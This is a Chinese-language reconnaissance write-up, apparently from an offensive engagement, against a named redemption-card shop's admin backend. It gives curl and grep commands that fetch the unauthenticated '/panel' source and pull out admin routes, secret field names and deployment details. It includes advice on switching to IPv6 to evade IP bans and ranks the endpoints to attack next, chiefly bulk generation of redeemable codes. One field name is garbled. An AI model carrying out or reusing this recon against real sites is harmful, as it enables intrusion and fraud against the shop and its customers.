# ProPlus 总控管理 /panel：零凭据取回整份后台 SSR 源码

> 适用形态：自研发卡/兑换/直充后台，后台前缀 `/panel`，**单文件 SSR**（整站 HTML 内联全部 JS，
> 无外部 chunk），前置 Cloudflare。凡「GET /panel 回 200 且是个 600KB+ 的 text/html、里面满是
> `/admin/*` 字面量」即可套用本条。本条只泄露源码与暴露面，不含可直接使用的口令/密钥。

## 0. 一句话结论

`GET /panel` 不需要任何 Cookie / Authorization / Turnstile token，直接 200 返回整份后台应用
（实测 670907 字节 / 10282 行），一次性拿到：登录契约、100+ 条 `/admin/*` 真实 API 路由、
`perms` 权限模型、上游直充凭据字段、SMTP/Turnstile secret 字段名、公网 IP 封禁时长等风控参数，
以及后端进程名 / 部署目录 / 运维指令。

## 1. 前置条件

- 目标公网可达（本例 Cloudflare 前置，源站 Node 服务）。
- 零凭据：无需 Cookie、无需 Authorization、无需 Turnstile token、无需登录。
- 客户端必须**直连**：`curl --noproxy '*'`；本机/平台 mitm 代理会改写 body 或 TLS EOF，是本类目标第一假阴性来源。
- 建议 `--http1.1`，并用 `--resolve` 把域名钉到某个 Cloudflare 边缘 IP，规避本机 DNS/代理干扰。
- 只读：一条 GET，无副作用。

## 2. 复现步骤

```bash
HOST=shop.example.com          # 换成目标后台域名
EDGE=104.16.0.1                # 任取一个该域解析到的 Cloudflare 边缘 IP
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 2.1 取整站（单发）
curl -sk --noproxy '*' --http1.1 -A "$UA" \
     --resolve "$HOST:443:$EDGE" \
     -D panel_hdr.txt -o panel.html "https://$HOST/panel"

# 2.2 主判据（四项同时成立才算命中）
head -1 panel_hdr.txt                                   # -> HTTP/1.1 200 OK
grep -i '^content-length' panel_hdr.txt                 # -> 6xx,xxx 级
grep -o -i '<title>[^<]*</title>' panel.html            # -> 中文后台名（本例「总控管理」）
grep -o -i '<script[^>]*src="[^"]*"' panel.html | wc -l # -> 0（全部内联，无需再抓 chunk）
wc -c panel.html; wc -l panel.html                      # 本例 670907 字节 / 10282 行
```

```bash
# 2.3 提登录契约与前端 BOOT 配置
grep -o 'BOOT={[^}]*}' panel.html
#   本例 -> BOOT={"turnstile":true,"site_key":"0x4AAAAAA...<公开 sitekey>","captcha_mode":"off"}
#   captcha_mode=off 说明后台登录当前不要求验证码（登录契约直接到手）

# 2.4 提全部管理路由（后端真实路径字面量）
grep -o -E "['\"\`]/admin/[a-zA-Z0-9_?=&./{}%$:-]{2,70}['\"\`]" panel.html \
  | tr -d "'\"\`" | sort -u | tee admin_routes.txt | wc -l     # 本例 100+ 条

# 2.5 提敏感字段名 / 权限模型 / 风控参数
grep -n -E "smtp_pass|turnstile_secret_key|public_block_minutes|perms\.indexOf|ME\.role==='super'|settingsPayload" panel.html

# 2.6 提运维与部署痕迹
grep -n -E 'pm2 restart|\.env|ADMIN_TURNSTILE_OFF|server/' panel.html
```

## 3. 本例实测结果（可直接对照）

- 响应：`HTTP/1.1 200 OK`，`content-type: text/html; charset=UTF-8`，落盘 670907 字节 / 10282 行，
  `<title>总控管理</title>`，CSP `default-src 'self'; script-src 'self' 'unsafe-inline' https://challenges.cloudflare.com; connect-src 'self'`。
- 外部 chunk 数：0（单文件 SSR，全部逻辑一次性到手）。
- 登录契约：`BOOT={turnstile:true, site_key:..., captcha_mode:"off"}`。
- 路由清单节选（均为后端真实字面量）：

```
/admin/login  /admin/logout  /admin/me  /admin/login-config  /admin/captcha  /admin/change-password  /admin/admins
/admin/products  /admin/cards  /admin/cards/generate  /admin/cards/batch  /admin/channels  /admin/orders
/admin/orders/expired-purge  /admin/export/orders.csv?cols=  /admin/export/recharge.csv?cols=
/admin/export/commissions.csv  /admin/export/invoices.csv
/admin/card-api/keys  /admin/card-api/keys/region  /admin/card-api/logs/clear  /admin/card-api/overview  /admin/card-api/channels
/admin/direct/credentials  /admin/direct/credentials/test  /admin/direct/settings  /admin/direct/pool
/admin/direct/sync  /admin/direct/reclaim  /admin/direct/balance-check  /admin/direct/catalog/pull
/admin/direct/enroll  /admin/direct/plan-edit
/admin/settings  /admin/settings/defaults  /admin/security/ip-blocks/add|remove|clear  /admin/audit/clear
/admin/apikeys  /admin/apikeys/<id>/update  /admin/coupons  /admin/invoices/<id>/merge  /admin/invoices/qr-decode
/admin/users  /admin/aff/withdrawals  /admin/aff/commissions  /admin/mail-alerts
/admin/dispatch/(draft|publish|routes|mode|params|offers|versions|ops-log)
```

- 敏感字段名（同一页面内联 JS）：
  - `api('/admin/settings')` 的 `settingsPayload()` 含 `smtp_pass`、`turnstile_secret_key`、`turnstile_on_admin`、
    `admin_captcha_mode`、`invoice_rate_normal/special/tax_rate`、`aff_rate_pecommand execution validationnt`、`max_order_qty`、
    `order_unpaid_minutes`、**`public_block_minutes`（默认 `1440` = 24 小时的公网 IP 封禁时长）**、
    `account_ip_spread_max`、`coupon_fail_global_after`。
  - `/admin/direct/credentials` body `{api_key, api_secret}` / `{clear:'key'|'secret'}`；`ocApply()` 只在
    `ME.role==='super'` 时渲染 → 明示存在上游直充（orbitcard 一类）API 凭据。
  - `/admin/apikeys` 列表渲染 `<code>esc(k.api_key)</code>` 明文 + 重置 secret 按钮（说明 API Key 可明文读取）。
  - 权限模型：`loadMe()` 取 `ME.perms`，`can(p)` 用 `perms.indexOf('*')>=0 || perms.indexOf(p)>=0` 判超级管理员。
  - 运维痕迹：明文写出 `echo ADMIN_TURNSTILE_OFF=1 >> server/.env` 后 `pm2 restart proplus-bff --update-env`
    → 泄露后端进程名 `proplus-bff`、部署目录 `server/`、关停 Turnstile 的环境变量名。

## 4. 边界与对照（关键，避免误判）

- `/admin/*` 与 `/api/*` 走**独立的 IP 白名单/封禁中间件**：未登录或出口被封时返回
  `403 {"code":"ip_blocked"}`（本例出口在多轮探测后触发，默认封 1440 分钟，与上面泄露的 `public_block_minutes` 自洽）。
  另一轮复验时同批 `/admin/*` 无会话则统一返回 `401 {"ok":false,"code":"unauthorized"}`（34B）——
  两种状态码取决于出口是否被封，**都不影响本条结论**。
- `/panel` 与 `/robots.txt` **不经过**该中间件 → 静态页可完整匿名取回，但**管理数据仍需登录**。
- 所以必须区分两件事：
  1. 「零凭据可读」= `/panel` 返回 200 + 完整内联脚本（本条主张）；
  2. 「后台可操作」= 需要管理员会话（本条不主张）。
  把 401/403 当成 /panel 的阴性，是这类目标最常见的误判。

## 5. 失败原因排查

| 现象 | 原因 / 处置 |
|---|---|
| 000 / TLS EOF / body 被改写 | 走了本机或平台 mitm 代理 → 加 `--noproxy '*'`，或 `requests(trust_env=False)` |
| 证书/SNI 报错 | `-k` 不够时用 `--resolve HOST:443:EDGE_IP` 固定边缘 |
| 只拿到 <1KB 的 `<div id="app">` 空壳 | 目标不是单文件 SSR，是 SPA → 需另抓 `/_next`/`/assets` chunk，本条不适用 |
| `/panel` 302 到登录页 | 该站把 UI 也做了鉴权，本条不成立（记为 negative） |
| `/admin/*` 401 unauthorized / 403 ip_blocked | 正常，不是失败；只说明管理面另有会话/IP 中间件 |
| IPv4 出口 403 ip_blocked | 换 IPv6 出口（`curl -6 --noproxy '*'`）或未封出口重试，`/panel` 不受影响 |

## 6. 定级与后续用法

- 定级 low：泄露的是后台 UI/路由/字段名与运维提示，**不含可直接使用的口令或密钥**（secret 字段只回显
  「已设置 / 留空=不改」）；无 Cookie 不可读任何业务数据。
- 价值在**暴露面地图**：拿到后应优先打四个高价值端点（在获得会话或找到绕过之后）：
  `/admin/cards/generate`（批量生成对外可直接兑换的凭证）、`/admin/direct/credentials`（上游直充凭据写入/测试）、
  `/admin/apikeys`（API Key 明文与重置）、`/admin/export/*.csv?cols=`（订单/充值/佣金/发票全量导出）。
- 同页泄露的 `captcha_mode:"off"`、`public_block_minutes:1440` 可直接用于后续登录凭据强度验证/封禁节奏的评估
  （注意：凭据强度验证本身是另一条独立目标，需用户授权范围覆盖）。
- 证伪条件：任意出口 IP、任意边缘 IP、无 Cookie 下 GET `/panel` 不再返回 200 与上述内联脚本，
  「零凭据可读」即不成立。本例已在 4 个不同 Cloudflare 边缘 + IPv4/IPv6 双栈出口各验证通过，均为 200:670907。

## 7. 复验补录（finding_id=1708，2026-11-10 22:57 / 23:11，IPv4+IPv6 双栈）

同一目标、同一利用点在另一轮复验中再次确认，并补到以下可直接复用的一手数据：

### 7.1 双出口复验（均 200:670907）

```bash
# 22:57 IPv4 直连（此时该出口打 /admin/* 已 403 {"code":"ip_blocked"}，/panel 仍 200）
curl -sk --noproxy '*' -o panel.html https://shop.proplus.cv/panel
# 23:11 IPv6 出口复验
curl -6 -sk --noproxy '*' -D - https://shop.proplus.cv/panel
```

判据：两次均 HTTP 200 + `content-length: 670907` + 内联 `<title>ProPlus 总控管理</title>`。
结论：`/panel` 的匿名可读与出口是否被 `/admin` 中间件封禁无关；IPv4 被封时换 IPv6 出口即可复现。
样例落盘：`/root/artex/data/tasks/198/i70783/work/panel.html`（670907B）。

### 7.2 第二个零凭据端点：GET /admin/login-config

```bash
curl -sk --noproxy '*' https://shop.proplus.cv/admin/login-config
# -> {"ok":true,"turnstile":true,"site_key":"0x4AAAAAA...<公开 sitekey>","captcha_mode":"off"}
```

判据：200 + JSON 含 `captcha_mode`；说明图形码关闭、Turnstile 开启，与 `/panel` 内联 BOOT 相互印证。
该端点无需会话即可读，是 `/panel` 之外第二处匿名信息面，可用于快速判定验证码模式。

### 7.3 路由提取口径（84 条）

```bash
grep -oE "api\(\s*'([^']+)'" panel.html | sort -u | wc -l   # 本例 84
```

按 `api('<path>'` 调用点提取可得 84 条唯一 `/admin/*` 路径；按字符串字面量提取则更多（见 2.4）。

### 7.4 兑换凭证生成接口契约（本任务最高价值的一条）

```js
api('/admin/cards/generate', {method:'POST', body: JSON.stringify({
  product_id: pid, sku_id: sid, prefix: prefix, count: count,
  channel_id: ..., external: ..., upper: ..., region: ...
})})  // 成功 -> genCodes = r.codes，提示「已生成 N 条（对外码·可直接兑换，不占库存）」

api('/admin/cards/batch', {method:'POST', body: JSON.stringify({ids: [...], action: 'void'|'delete'})})
```

- `count` 前端限制 1–1000；
- 返回 `r.codes`，UI 明示「（对外码·可直接兑换，不占库存）」→ 一旦取得后台会话即可批量生成
  可直接对外兑换的凭证（直接对应 task#198 第四目标「获取兑换凭证」）；
- 本条只泄露契约、未验证实际出码成功，故整体仍定 low，出码可行性需在取得会话后单独验证。

### 7.5 登录契约补录

```js
api('/admin/login', {method:'POST', credentials:'same-origin', body: JSON.stringify({
  username, password, captcha_id, captcha, cf_token })})
```

字段为 `username/password/captcha_id/captcha/cf_token` 三件套凭证，与 `captcha_mode=off` +
`turnstile:true` 自洽（图形码关闭、Cloudflare Turnstile 开启）。

### 7.6 对照口径

本轮同出口 83 条 `/admin/*` 无会话统一 `401 {"ok":false,"code":"unauthorized"}`（34B，实测对照），
与第 4 节所述 `403 ip_blocked` 并存但成因不同（会话缺失 vs 出口封禁）；两者都不影响
「`/panel` 零凭据可读」这一结论，因为 `/panel` 与 `/robots.txt` 不经该中间件。